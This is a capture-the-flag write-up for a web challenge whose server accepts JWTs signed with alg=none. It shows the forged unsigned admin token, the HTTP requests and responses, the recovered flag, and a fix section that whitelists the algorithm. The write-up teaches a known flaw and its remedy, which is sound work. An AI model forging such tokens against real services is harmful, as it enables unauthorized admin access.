# Auth Gateway - none means all? Write-up

## Challenge Information

- Challenge name: `Auth Gateway - none means all?`
- Category: Web
- Goal: obtain admin privileges and retrieve the flag
- Flag: `FCTF{jwt_none_algorithm_confusion}`

## Vulnerability Overview

This challenge is vulnerable to a JWT authentication flaw because the server accepts tokens with `alg = none`.

Instead of strictly verifying the signature, the backend also accepts an unsigned JWT. As a result, an attacker can forge a token with the `admin` role and send it to the server without knowing the secret key.

## Step 1. Enumerating the Endpoints

From the challenge description, the application exposes three main endpoints:

- `POST /api/login`
- `GET /api/me`
- `GET /api/admin/flag`

Quick testing showed:

- `/api/me` without a token:

```json
{"error":"Missing bearer token","ok":false}
```

- `/api/admin/flag` without a token:

```json
{"error":"Missing bearer token","ok":false}
```

This immediately suggests that authentication is handled through the following header:

```http
Authorization: Bearer <jwt>
```

## Step 2. Bootstrapping Through the Gateway

The challenge is deployed behind a gateway:

```text
gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=...
```

To communicate with the internal application, the gateway must first be initialized so it can set the session cookie:

```text
FCTF_Auth_Token
```

The exploit script performs this bootstrap step with:

```http
GET /?fctftoken=<gateway-token>
```

After that, requests to the actual challenge endpoints can be made normally through the same session.

## Step 3. Inferring the Attack from the Challenge Name

The challenge title gives away the intended vulnerability:

```text
none means all?
```

In the context of JWTs, this strongly hints at the classic issue where:

- the JWT header uses `alg = none`
- the server parses the token but does not verify any signature

A normal JWT has the following format:

```text
base64url(header).base64url(payload).base64url(signature)
```

If `alg = none`, the signature part can be left empty:

```text
base64url(header).base64url(payload).
```

## Step 4. Forging an Unsigned JWT

We create the following header:

```json
{"alg":"none","typ":"JWT"}
```

Then we craft an admin payload:

```json
{"sub":"admin","role":"admin"}
```

The final token becomes:

```text
<base64url(header)>.<base64url(payload)>.
```

The actual exploit token used was:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

Important details:

- `alg` must be lowercase `none`
- the signature is empty, but the trailing dot must remain

## Step 5. Confirming That the Token Is Accepted

We send the following request:

```http
GET /api/me
Authorization: Bearer <unsigned-jwt>
```

The server responds with:

```json
{"ok":true,"payload":{"role":"admin","sub":"admin"}}
```

This confirms two things:

1. the server accepts an unsigned JWT
2. the backend trusts the payload without enforcing signature verification

## Step 6. Retrieving the Flag

We then request:

```http
GET /api/admin/flag
Authorization: Bearer <unsigned-jwt>
```

The server returns:

```json
{"flag":"FCTF{jwt_none_algorithm_confusion}","ok":true}
```

## Step 7. Why This Payload Works

Testing showed that:

- using only `sub = admin` is not enough
- `role = admin` is also required

For example:

```json
{"sub":"admin"}
```

can still work with `/api/me`, but `/api/admin/flag` responds with:

```json
{"error":"Admin role required","ok":false}
```

This means the backend authorizes access based on:

```json
"role": "admin"
```

rather than relying only on the username.

## Step 8. Exploit Script

The exploit script is available here:

- [solve.py](</d:/ctf/iahn/Auth Gateway - none means all/solve.py>)

The script clearly follows these steps:

1. parse the gateway URL
2. bootstrap the session through the gateway
3. forge a JWT with `alg=none`
4. verify access through `/api/me`
5. retrieve the flag from `/api/admin/flag`

Run it with:

```powershell
cd "d:\ctf\iahn\Auth Gateway - none means all"
python solve.py
```

## Step 9. Root Cause

The bug exists because the backend:

- trusts the `alg` value provided by the client
- allows `alg = none`
- parses and trusts the payload without requiring signature verification

This is a classic JWT implementation mistake.

Once signature verification is skipped, the token no longer provides any real authentication, because anyone can forge arbitrary claims such as:

```json
{"role":"admin"}
```

## Step 10. How to Fix It

The backend should:

1. never allow `alg = none`
2. strictly whitelist the expected algorithm, for example only `HS256` or only `RS256`
3. always verify the signature before trusting the payload
4. never let the library auto-select or fall back to an algorithm

For example, a safe implementation would look like:

```python
jwt.decode(token, key, algorithms=["HS256"])
```

Or for RSA-based verification:

```python
jwt.decode(token, public_key, algorithms=["RS256"])
```

Most importantly:

- do not derive `algorithms` from user input
- do not permit `none`

## Conclusion

This was a straightforward JWT challenge, and the title heavily hinted at the intended flaw.

The exploitation flow was:

1. bootstrap access through the gateway
2. forge an unsigned JWT with `alg = none`
3. include `role = admin` in the payload
4. send the token via `Authorization: Bearer`
5. retrieve the flag

Final flag:

```text
FCTF{jwt_none_algorithm_confusion}
```
